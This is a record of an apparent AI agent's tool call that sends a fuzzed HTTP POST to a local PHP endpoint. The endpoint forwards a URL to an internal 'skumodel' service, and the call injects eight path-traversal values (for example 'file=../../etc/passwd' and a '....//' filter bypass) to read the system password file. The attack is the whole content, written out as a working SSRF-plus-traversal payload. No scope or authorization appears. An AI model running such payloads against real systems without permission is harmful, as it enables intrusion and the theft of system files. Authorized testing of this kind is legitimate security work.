# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://skumodel:4455/sku_read?{{params(k)}}"},"fuzztag":true,"identifier":"","max-body-size":0,"max-requests":8,"method":"POST","regexp-match":"Phar file not found","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"k":["file=../../etc/passwd","file=../etc/passwd","path=../../etc/passwd","phar=../../etc/passwd","name=../../etc/passwd","phar=../etc/passwd","file=....//....//etc/passwd","phar=../../../../etc/passwd"]}},"identifier":"test_sku_read_traversal_params"}
```

